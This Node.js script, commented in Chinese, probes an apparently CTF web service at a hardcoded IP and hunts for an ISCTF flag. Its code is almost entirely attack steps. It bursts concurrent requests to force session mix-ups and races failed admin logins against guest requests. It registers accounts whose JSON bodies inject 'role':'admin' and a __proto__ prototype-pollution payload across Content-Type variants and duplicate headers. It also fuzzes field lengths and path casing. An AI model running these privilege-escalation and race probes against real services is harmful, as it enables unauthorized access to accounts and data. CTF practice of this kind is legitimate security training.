// probe67: 并发串号 / session 竞态 / Content-Type 变体 / 大 body 边界
import http from 'node:http';

const HOST = '110.42.47.164';
const PORT = Number(process.argv[2] || 32073);

// 单连接 keep-alive agent，制造同连接串行/并发
const agent = new http.Agent({ keepAlive: true, maxSockets: 1 });

const raw = (path, { method = 'GET', headers = {}, body = null } = {}) =>
  new Promise((resolve, reject) => {
    const req = http.request({ host: HOST, port: PORT, path, method, headers, agent }, (res) => {
      let d = '';
      res.on('data', (c) => (d += c));
      res.on('end', () => resolve({ status: res.statusCode, text: d, sc: res.headers['set-cookie'] || [] }));
    });
    req.on('error', reject);
    if (body) req.write(body);
    req.end();
  });

const jpath = (p, o = {}) => raw(p, { ...o, headers: { 'content-type': 'application/json', ...(o.headers || {}) } });

const reg = async (u, p = 'Passw0rd!', extraH = {}) => {
  const r = await jpath('/api/register', { method: 'POST', body: JSON.stringify({ username: u, password: p }), headers: extraH });
  const m = r.sc.join(';').match(/sid=([0-9a-f]+)/);
  return { status: r.status, sid: m ? m[1] : null, text: r.text };
};
const me = async (sid) => (await raw('/api/me', { headers: { cookie: `sid=${sid}` } })).text.trim();

(async () => {
  console.log(`target ${HOST}:${PORT}`);

  console.log('\n=== 1) 同连接 40 个并发 /api/me（检测全局变量串号）');
  const g = await reg('p67' + Math.random().toString(36).slice(2, 8));
  console.log(`  guest sid=${g.sid} me=${await me(g.sid)}`);
  const ps = [];
  for (let i = 0; i < 40; i++) ps.push(me(g.sid));
  const rs = await Promise.all(ps);
  const uniq = {};
  rs.forEach((t) => (uniq[t] = (uniq[t] || 0) + 1));
  console.log('  ' + JSON.stringify(uniq));

  console.log('\n=== 2) 并发 login(bad admin) 与 /api/me(guest)（检测 session 串号）');
  const mix = [];
  for (let i = 0; i < 20; i++) {
    mix.push(jpath('/api/login', { method: 'POST', body: JSON.stringify({ username: 'admin', password: 'x' + i }) }));
    mix.push(raw('/api/me', { headers: { cookie: `sid=${g.sid}` } }));
    mix.push(raw('/cos/blog-assets-1250000000/flag-part2.txt', { headers: { cookie: `sid=${g.sid}` } }));
  }
  const mr = await Promise.all(mix);
  const st = mr.map((r) => r.status);
  const cnt = {};
  st.forEach((s) => (cnt[s] = (cnt[s] || 0) + 1));
  console.log('  status 分布: ' + JSON.stringify(cnt));
  const odd = mr.filter((r) => r.status === 200 && r.text.includes('ISCTF'));
  if (odd.length) console.log('\n%%%% FLAG %%%%\n' + odd[0].text);

  console.log('\n=== 3) Content-Type 变体注册（是否绕过 JSON 解析差异）');
  const cts = [
    'application/json',
    'application/json; charset=utf-8',
    'application/json;charset=UTF-8',
    'text/plain',
    'text/json',
    'application/x-www-form-urlencoded',
    'application/json \t',
    'APPLICATION/JSON',
    '',
  ];
  for (const ct of cts) {
    const u = 'p67c' + Math.random().toString(36).slice(2, 8);
    const body = `{"username":"${u}","password":"p","role":"admin","__proto__":{"role":"admin"}}`;
    const r = await raw('/api/register', { method: 'POST', headers: ct ? { 'content-type': ct } : {}, body });
    const m = r.sc.join(';').match(/sid=([0-9a-f]+)/);
    const role = m ? await me(m[1]) : 'n/a';
    console.log(`  ct=${JSON.stringify(ct).padEnd(38)} status=${r.status} me=${role}`);
  }

  console.log('\n=== 4) 重复 Content-Type 头');
  {
    const u = 'p67d' + Math.random().toString(36).slice(2, 8);
    const body = `{"username":"${u}","password":"p","role":"admin"}`;
    const r = await new Promise((res, rej) => {
      const req = http.request({ host: HOST, port: PORT, path: '/api/register', method: 'POST', agent,
        headers: { 'content-type': ['application/json', 'text/plain'] } }, (x) => {
        let d = ''; x.on('data', (c) => (d += c)); x.on('end', () => res({ status: x.statusCode, text: d, sc: x.headers['set-cookie'] || [] }));
      });
      req.on('error', rej); req.write(body); req.end();
    });
    const m = r.sc.join(';').match(/sid=([0-9a-f]+)/);
    console.log(`  双 CT -> ${r.status} me=${m ? await me(m[1]) : 'n/a'}`);
  }

  console.log('\n=== 5) 超长 username / 超长 password 边界');
  for (const n of [19, 20, 21, 100, 1000, 10000]) {
    const u = 'a'.repeat(Math.max(3, n));
    const r = await reg(u, 'p');
    console.log(`  username len=${n} -> ${r.status} ${r.text.slice(0, 60)}`);
  }
  for (const n of [1, 100, 1000, 10000, 100000]) {
    const r = await reg('p67p' + Math.random().toString(36).slice(2, 8), 'p'.repeat(n));
    console.log(`  password len=${n} -> ${r.status} ${r.text.slice(0, 60)}`);
  }

  console.log('\n=== 6) /api/me 在不同 method / 大小写路径');
  for (const [p, m] of [['/api/me', 'GET'], ['/api/ME', 'GET'], ['/api/Me', 'GET'], ['/API/ME', 'GET'], ['/api/me/', 'GET'], ['/api/me', 'post']]) {
    const r = await raw(p, { method: m.toUpperCase(), headers: { cookie: `sid=${g.sid}` } });
    console.log(`  ${m.toUpperCase().padEnd(5)} ${p.padEnd(10)} ${r.status} ${r.text.slice(0, 50).replace(/\n/g, ' ')}`);
  }

  agent.destroy();
})();
